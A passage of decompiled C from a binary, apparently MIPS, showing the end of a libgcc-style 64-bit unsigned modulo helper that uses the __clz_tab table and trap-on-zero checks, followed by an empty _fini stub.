      uVar7 = in_a0 >> (uVar4 & 0x1f);
      uVar12 = uVar7 / uVar10;
      if (uVar10 == 0) {
        trap(0x1c00);
      }
      uVar5 = in_a1 >> (uVar4 & 0x1f) | in_a0 << (uVar11 & 0x1f);
      uVar9 = in_a1 << (uVar11 & 0x1f);
      uVar3 = uVar7 % uVar10 << 0x10 | uVar5 >> 0x10;
      uVar13 = (uVar2 & 0xffff) * uVar12;
      uVar8 = in_a3 << (uVar11 & 0x1f);
      uVar7 = uVar12;
      if (uVar3 < uVar13) {
        uVar3 = uVar3 + uVar2;
        uVar7 = uVar12 - 1;
        if ((uVar2 <= uVar3) && (uVar3 < uVar13)) {
          uVar7 = uVar12 - 2;
          uVar3 = uVar3 + uVar2;
        }
      }
      uVar12 = (uVar3 - uVar13) / uVar10;
      if (uVar10 == 0) {
        trap(0x1c00);
      }
      uVar3 = (uVar3 - uVar13) % uVar10 << 0x10 | uVar5 & 0xffff;
      uVar5 = (uVar2 & 0xffff) * uVar12;
      uVar10 = uVar12;
      if (uVar3 < uVar5) {
        uVar3 = uVar3 + uVar2;
        uVar10 = uVar12 - 1;
        if ((uVar2 <= uVar3) && (uVar3 < uVar5)) {
          uVar10 = uVar12 - 2;
          uVar3 = uVar3 + uVar2;
        }
      }
      lVar1 = (ulonglong)(uVar7 << 0x10 | uVar10) * (ulonglong)uVar8;
      uVar10 = (uint)lVar1;
      uVar7 = (uint)((ulonglong)lVar1 >> 0x20);
      uVar3 = uVar3 - uVar5;
      if ((uVar3 < uVar7) || ((uVar3 == uVar7 && (uVar9 < uVar10)))) {
        uVar8 = uVar10 - uVar8;
        lVar1 = CONCAT44((uVar7 - uVar2) - (uint)(uVar10 < uVar8),uVar8);
      }
      uVar2 = uVar9 - (int)lVar1;
      uVar7 = (uVar3 - (int)((ulonglong)lVar1 >> 0x20)) - (uint)(uVar9 < uVar2);
      return CONCAT44(uVar7 >> (uVar11 & 0x1f),uVar7 << (uVar4 & 0x1f) | uVar2 >> (uVar11 & 0x1f));
    }
    if ((in_a2 < in_a0) || (uVar4 = in_a1, in_a3 <= in_a1)) {
      uVar4 = in_a1 - in_a3;
      in_a0 = (in_a0 - in_a2) - (uint)(in_a1 < uVar4);
    }
    return CONCAT44(in_a0,uVar4);
  }
  if (in_a0 < in_a3) {
    if (in_a3 < 0x10000) {
      iVar6 = (in_a3 < 0x100 ^ 1) << 3;
    }
    else if (in_a3 < 0x1000000) {
      iVar6 = 0x10;
    }
    else {
      iVar6 = 0x18;
    }
    uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
    uVar7 = 0x20 - uVar4;
    if (uVar4 != 0x20) {
      in_a3 = in_a3 << (uVar7 & 0x1f);
      in_a0 = in_a1 >> (uVar4 & 0x1f) | in_a0 << (uVar7 & 0x1f);
      in_a1 = in_a1 << (uVar7 & 0x1f);
    }
    uVar4 = in_a3 >> 0x10;
    if (uVar4 == 0) {
      trap(0x1c00);
    }
    uVar2 = in_a0 % uVar4 << 0x10 | in_a1 >> 0x10;
    uVar11 = (in_a0 / uVar4) * (in_a3 & 0xffff);
    if (uVar2 < uVar11) {
      uVar2 = uVar2 + in_a3;
      if ((in_a3 <= uVar2) && (uVar2 < uVar11)) {
        uVar2 = uVar2 + in_a3;
      }
    }
    uVar10 = (uVar2 - uVar11) % uVar4;
    if (uVar4 == 0) {
      trap(0x1c00);
    }
    uVar4 = ((uVar2 - uVar11) / uVar4) * (in_a3 & 0xffff);
    goto LAB_0005cfe8;
  }
  if (in_a3 == 0) {
    in_a3 = 1 / 0;
    trap(0x1c00);
  }
  if (in_a3 < 0x10000) {
    iVar6 = (in_a3 < 0x100 ^ 1) * 8;
    uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
    uVar7 = 0x20 - uVar4;
    if (uVar4 != 0x20) goto LAB_0005d1dc;
LAB_0005d130:
    uVar10 = in_a0 - in_a3;
    uVar11 = in_a3 >> 0x10;
    uVar4 = in_a3 & 0xffff;
  }
  else {
    iVar6 = 0x10;
    if (0xffffff < in_a3) {
      iVar6 = 0x18;
    }
    uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
    uVar7 = 0x20 - uVar4;
    if (uVar4 == 0x20) goto LAB_0005d130;
LAB_0005d1dc:
    in_a3 = in_a3 << (uVar7 & 0x1f);
    uVar2 = in_a0 >> (uVar4 & 0x1f);
    uVar11 = in_a3 >> 0x10;
    if (uVar11 == 0) {
      trap(0x1c00);
    }
    uVar10 = in_a1 >> (uVar4 & 0x1f);
    uVar4 = in_a3 & 0xffff;
    in_a1 = in_a1 << (uVar7 & 0x1f);
    uVar10 = uVar10 | in_a0 << (uVar7 & 0x1f);
    uVar12 = uVar2 % uVar11 << 0x10 | uVar10 >> 0x10;
    uVar2 = (uVar2 / uVar11) * uVar4;
    if (uVar12 < uVar2) {
      uVar12 = uVar12 + in_a3;
      if ((in_a3 <= uVar12) && (uVar12 < uVar2)) {
        uVar12 = uVar12 + in_a3;
      }
    }
    if (uVar11 == 0) {
      trap(0x1c00);
    }
    uVar10 = (uVar12 - uVar2) % uVar11 << 0x10 | uVar10 & 0xffff;
    uVar2 = ((uVar12 - uVar2) / uVar11) * uVar4;
    if (uVar10 < uVar2) {
      uVar10 = uVar10 + in_a3;
      if ((in_a3 <= uVar10) && (uVar10 < uVar2)) {
        uVar10 = uVar10 + in_a3;
      }
    }
    uVar10 = uVar10 - uVar2;
  }
  if (uVar11 == 0) {
    trap(0x1c00);
  }
  uVar2 = uVar10 % uVar11 << 0x10 | in_a1 >> 0x10;
  uVar12 = (uVar10 / uVar11) * uVar4;
  if (uVar2 < uVar12) {
    uVar2 = uVar2 + in_a3;
    if ((in_a3 <= uVar2) && (uVar2 < uVar12)) {
      uVar2 = uVar2 + in_a3;
    }
  }
  uVar10 = (uVar2 - uVar12) % uVar11;
  if (uVar11 == 0) {
    trap(0x1c00);
  }
  uVar4 = ((uVar2 - uVar12) / uVar11) * uVar4;
LAB_0005cfe8:
  uVar2 = uVar10 << 0x10 | in_a1 & 0xffff;
  if (((uVar2 < uVar4) && (uVar2 = uVar2 + in_a3, in_a3 <= uVar2)) && (uVar2 < uVar4)) {
    uVar2 = uVar2 + in_a3;
  }
  return (UDItype)(uVar2 - uVar4 >> (uVar7 & 0x1f));
}

// ---- _fini @ 0005d460 ----

void _fini(void)

{
  return;
}
